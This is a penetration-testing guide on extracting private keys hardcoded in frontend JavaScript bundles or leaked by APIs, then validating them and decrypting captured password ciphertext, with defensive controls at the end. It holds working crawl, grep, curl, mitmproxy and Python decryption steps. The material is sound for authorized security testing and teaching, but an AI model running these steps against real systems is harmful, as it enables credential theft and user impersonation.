# Frontend Bundle Secret Extraction Guide

> Companion to `secret-management-attack/SKILL.md`. Covers the extraction, validation, and exploitation of cryptographic keys shipped in frontend JavaScript bundles.
> Grounded in the 2026-12-20 engagement: a frontend hardcoded RSA private key (password encryption ineffective) and an application-list API leaking `privateKey`.

## 1. Why Frontend Keys Matter

A private key in a browser bundle is not "obfuscation" — it is a **public key with extra steps**. Anyone who can load the page can extract it. The consequences:

- **Password encryption becomes reversible**: the client encrypts the password with the public key; the attacker holds the private key and decrypts the ciphertext.
- **Signature forgery becomes possible**: if the same key signs requests, the attacker can sign arbitrary requests.
- **Cross-application blast radius**: one leaked key may unlock multiple integrated applications.

## 2. Bundle Discovery

### 2.1 Inventory the Assets

```bash
# Crawl and collect JS chunks
katana -u https://app.target.com -jc -d 3 | grep '\.js$' | sort -u > js_urls.txt

# Download and concatenate
mkdir -p bundles
while read -r url; do
  curl -s "$url" -o "bundles/$(echo "$url" | md5sum | cut -c1-8).js"
done < js_urls.txt
```

### 2.2 Source Maps

```bash
# Check for source maps
for url in $(cat js_urls.txt); do
  curl -s "${url}.map" | head -c 200; echo " <- $url"
done

# Extract original source paths
curl -s https://app.target.com/app.js.map | jq -r '.sources[]'
```

Source maps often contain the original variable names and file paths, making key extraction trivial.

### 2.3 Inline Configuration

Search the HTML and JS for inline config objects:

```bash
grep -oE 'window\.__[A-Z_]+__\s*=\s*\{[^}]{0,500}' index.html
grep -oE '"(appKey|privateKey|secret|apiKey)"\s*:\s*"[^"]+"' bundles/*.js
```

## 3. Key Identification

### 3.1 PEM / DER Patterns

```bash
grep -oE '-----BEGIN [A-Z ]*PRIVATE KEY-----' bundles/*.js
grep -oE 'MIIE[A-Za-z0-9+/=]{100,}' bundles/*.js   # Base64 DER private key
```

### 3.2 JSEncrypt / CryptoJS Usage

```bash
grep -nE 'JSEncrypt|setPrivateKey|setPublicKey|CryptoJS|HmacSHA|RSAKey' bundles/*.js
```

### 3.3 RSA Parameter Sets

Look for modulus/exponent tuples:

```bash
grep -oE '"n"\s*:\s*"[0-9A-Za-z+/=]{50,}"' bundles/*.js
grep -oE '"e"\s*:\s*"[0-9A-Za-z+/=]{5,}"' bundles/*.js
grep -oE '"d"\s*:\s*"[0-9A-Za-z+/=]{50,}"' bundles/*.js   # private exponent — critical
```

The presence of `d` (private exponent) is definitive: it is a private key.

### 3.4 API Field Leakage

Some backends return the private key in an application-list or config response:

```bash
curl -s https://app.target.com/api/application/list \
     -H "Cookie: session=<low-priv>" | jq '.data[] | {appId, appKey, privateKey}'
```

If `privateKey` is present in a low-privilege response, it is a **critical** finding independent of the frontend bundle.

## 4. Pairing Validation

Never report a key without proving it is real. Two validation paths:

### 4.1 Public-Key Encryption → Private-Key Decryption

```python
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import hashes
import base64

private_key = serialization.load_pem_private_key(open("private.pem", "rb").read(), password=None)
public_key = private_key.public_key()

# Encrypt with the public key
ciphertext = public_key.encrypt(b"validation-test", padding.OAEP(
    mgf=padding.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None))

# Decrypt with the private key
plaintext = private_key.decrypt(ciphertext, padding.OAEP(
    mgf=padding.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None))
assert plaintext == b"validation-test"
```

### 4.2 Private-Key Signature → Public-Key Verification

```python
signature = private_key.sign(b"validation-test", padding.PKCS1v15(), hashes.SHA256())
public_key.verify(signature, b"validation-test", padding.PKCS1v15(), hashes.SHA256())
```

If either path succeeds, the key pair is valid and the finding is confirmed.

## 5. Ciphertext Decryption

If the application encrypts a password or other sensitive field with the public key, capture the ciphertext and decrypt it:

```bash
# Capture the login request
mitmproxy --mode reverse:https://app.target.com -p 8080

# Extract the encrypted password field
jq -r '.password' login_request.json > ciphertext.b64
```

```python
import base64
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import hashes

private_key = serialization.load_pem_private_key(open("private.pem", "rb").read(), password=None)
ciphertext = base64.b64decode(open("ciphertext.b64").read())
plaintext = private_key.decrypt(ciphertext, padding.PKCS1v15())
print(plaintext.decode())
```

**OPSEC**: decrypt only your own test-account ciphertext. Never decrypt or retain real user passwords.

## 6. Blast-Radius Assessment

For each extracted key, determine:

- Which applications use it (appId, appKey, baseUrl)
- Whether it signs requests, encrypts data, or both
- Whether it is shared across environments (test/prod)
- Whether rotation is possible without breaking integrations

## 7. Defense

| Control | Implementation |
|---|---|
| Never ship the private key | Keep it server-side; the client only needs the public key |
| Server-side proxy | Browser calls the backend; backend signs/encrypts |
| Field allowlist | Never return `privateKey` in API responses |
| Key rotation | Versioned `kid`, revocation, short-lived keys |
| Separate keys per app | One leaked key must not unlock all integrations |
| Bundle scanning | CI check for PEM/DER patterns before release |

## 8. Evidence Record

- Bundle URL and chunk name where the key was found
- The key fingerprint (SHA-256 of the public key), not the key itself in the report
- Pairing validation output
- Decryption proof with a test account (redacted)
- Blast-radius table

## 9. Test Cases

See `test-cases.md` TC-SM-019 through TC-SM-026.
